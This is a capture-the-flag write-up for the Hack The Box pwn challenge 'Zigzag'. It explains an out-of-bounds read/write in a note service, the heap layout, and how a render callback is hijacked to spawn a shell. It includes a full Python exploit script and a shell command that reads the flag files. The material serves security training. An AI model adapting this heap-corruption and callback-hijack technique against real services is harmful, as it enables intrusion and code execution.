---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "medium"
status: Documents
date_started: 2026-07-24
date_completed: 2026-07-24
tags:
  - htb
  - challenge
---

# Zigzag

## Overview

> [!note] Challenge Scenario
>
> > VAULTRIX note backend rewritten in Zig; leaked socket and countdown. Goal is to remove an auctioned note.
>
> The supplied artifact was a stripped x86-64 note-service binary named `zigzag`. The goal was to obtain command execution on the remote service and retrieve the challenge flag.

## Enumeration

The binary is an ELF64 x86-64 static PIE with NX and Full RELRO. Although stripped, reconstructing the command dispatcher at PIE offsets `0x134b0..0x14c85` revealed eight global note slots at `PIE+0x7c000` and these operations:

| Command         | Behavior                                                                               |
| --------------- | -------------------------------------------------------------------------------------- |
| `PUT key size`  | Allocates a data buffer and a separate descriptor, then stores the note in slot `key`. |
| `GET key len`   | Writes `len` bytes beginning at `note.data`.                                           |
| `PATCH key len` | Reads `len` bytes into `note.data`.                                                    |
| `RENDER key`    | Calls `note.render(note.data, note.len)`.                                              |
| `DEL key`       | Frees both allocations and clears the slot.                                            |

The descriptor is 24 bytes:

```c
struct Note {
    uint8_t *data;
    size_t len;
    void (*render)(uint8_t *, size_t);
};
```

`PUT` accepts sizes from 1 through 1024. In contrast, `GET` and `PATCH` accept requested lengths through 48 without requiring that the request fit inside `note.len`.

Two initially plausible alternatives were ruled out:

- **Use-after-free:** `DEL` frees both objects and clears the only slot pointer, while `PUT` rejects an occupied slot. No command dereferences a deleted note.
- **Template or format injection:** the default renderer uses fixed direct `write` calls and handles note contents as raw bytes.

## Vulnerability

The vulnerable checks are at PIE offsets `0x14b39..0x14b4f` for `GET` and `0x1426b..0x14286` for `PATCH`. Conceptually, they accept a request when:

```text
note + 24 <= data  OR  data + requested_len <= note + 16
```

This attempts to prevent overlap with sensitive descriptor metadata, but it is not a buffer-bound check. The code never verifies:

```text
requested_len <= note.len
```

Consequently, a short note can be read or written out of bounds by requesting the protocol maximum of 48 bytes. The unusual second comparison also permits a write ending at `note+16`, allowing the first two descriptor fields to be replaced.

## Exploitation

The complete chain is:

1. Create notes 0 and 1 with 24-byte data buffers.
2. Issue `GET 0 48` and `GET 1 48`; parse each data pointer from response offset 32.
3. Calculate note 1's descriptor as `data1 + 0x20`.
4. Issue `PATCH 0 48` with 32 filler bytes followed by `{note1_descriptor, 24}`.
5. Issue `GET 0 24` to read note 1's complete descriptor.
6. Subtract `0x14f30` from the leaked default callback to recover the PIE base.
7. Use `PATCH 0 24` to replace note 1's callback with `PIE+0x6b820` while retaining its data pointer and length.
8. Invoke `RENDER 1`.

The target at `PIE+0x6b820` is a hidden stub that executes `execve("/bin/sh", PIE+0x73e90, PIE+0xd2d0)` and ignores the arguments supplied by `RENDER`. Thus no ROP chain, libc leak, or GOT overwrite is needed.

### Exploit

The final exploit is preserved as `tasks/hackthebox/zigzag/solve.py`. This self-contained version shows the byte-exact remote chain:

```python
#!/usr/bin/env python3
import socket
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)
u64 = lambda x: struct.unpack("<Q", x)[0]



class Tube:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=10)

    def send(self, data):
        self.s.sendall(data)

    def recvn(self, size):
        out = b""
        while len(out) < size:
            chunk = self.s.recv(size - len(out))
            if not chunk:
                raise EOFError("connection closed")
            out += chunk
        return out

    def recvline(self):
        out = b""
        while not out.endswith(b"\n"):
            out += self.recvn(1)
        return out



def command(io, line, body=b""):
    io.send(line + b"\n" + body)


def expect_ok(io):
    assert io.recvline() == b"OK\n"


def read_value(io, size):
    assert io.recvn(6) == b"VALUE "
    data = io.recvn(size)
    assert io.recvn(1) == b"\n"
    return data


def main(host, port):
    io = Tube(host, port)
    assert b"VAULTRIX note-cache" in io.recvline()

    command(io, b"PUT 0 24", b"A" * 24)
    expect_ok(io)
    command(io, b"PUT 1 24", b"B" * 24)
    expect_ok(io)

    command(io, b"GET 0 48")
    leak0 = read_value(io, 48)
    command(io, b"GET 1 48")
    leak1 = read_value(io, 48)


    data0 = u64(leak0[32:40])
    data1 = u64(leak1[32:40])
    assert u64(leak0[40:48]) == 24
    assert u64(leak1[40:48]) == 24
    note1 = data1 + 0x20

    command(io, b"PATCH 0 48", b"C" * 32 + p64(note1) + p64(24))
    expect_ok(io)

    command(io, b"GET 0 24")
    victim_data, victim_len, callback = struct.unpack("<QQQ", read_value(io, 24))
    assert (victim_data, victim_len) == (data1, 24)
    pie = callback - 0x14F30
    print(f"heap: {data0:#x}, {data1:#x}; PIE: {pie:#x}", file=sys.stderr)


    command(io, b"PATCH 0 24", p64(data1) + p64(24) + p64(pie + 0x6B820))
    expect_ok(io)
    command(io, b"RENDER 1")

    io.send(b"cat /flag* flag* 2>/dev/null\nexit\n")
    while True:
        chunk = io.s.recv(4096)
        if not chunk:
            break
        sys.stdout.buffer.write(chunk)


if __name__ == "__main__":
    main(sys.argv[1], int(sys.argv[2]))
```

> [!info] Additional Notes
>
> ### Heap Layout and Primitive
>
> For a 24-byte note, the allocator places the data in a 32-byte size-class cell and allocates its descriptor immediately afterward:
>
> ```text
> data+0x00  24 bytes of note contents
> data+0x18   8 bytes of allocator padding
> data+0x20   descriptor.data
> data+0x28   descriptor.len
> data+0x30   descriptor.render
> ```
>
> Therefore, `GET key 48` returns the note data, padding, and the first 16 descriptor bytes. The qword at response offset 32 is the heap data pointer, so the descriptor address is `leaked_data + 0x20`.
>
> With two 24-byte notes, a 48-byte patch against note 0 can overwrite its own `data` and `len` fields:
>
> ```text
> 32 filler bytes || p64(note1_descriptor) || p64(24)
> ```
>
> After this corruption, note 0 points to note 1's descriptor. `GET 0 24` becomes an arbitrary 24-byte read, and `PATCH 0 24` becomes an arbitrary 24-byte write. Reading note 1's descriptor discloses all three fields, including its default render callback.
>
> ### Verification
>
> The local proof in `primitive_demo.py` demonstrated the deterministic adjacency, leaked the callback, and printed:
>
> ```text
> CALLBACK_HIJACK_OK
> ```
>
> The remote solve used the historical endpoint `154.57.164.69:32537`. This was an ephemeral challenge instance and should not be expected to remain reusable. One verified run produced:
>
> ```text
> [+] heap data0=0x7fac5b0c0000 data1=0x7fac5b0c0040
> [+] callback=0x7fac5b155f30 PIE=0x7fac5b141000
> HTB{REDACTED}
> ```

## Flag

`HTB{...}`
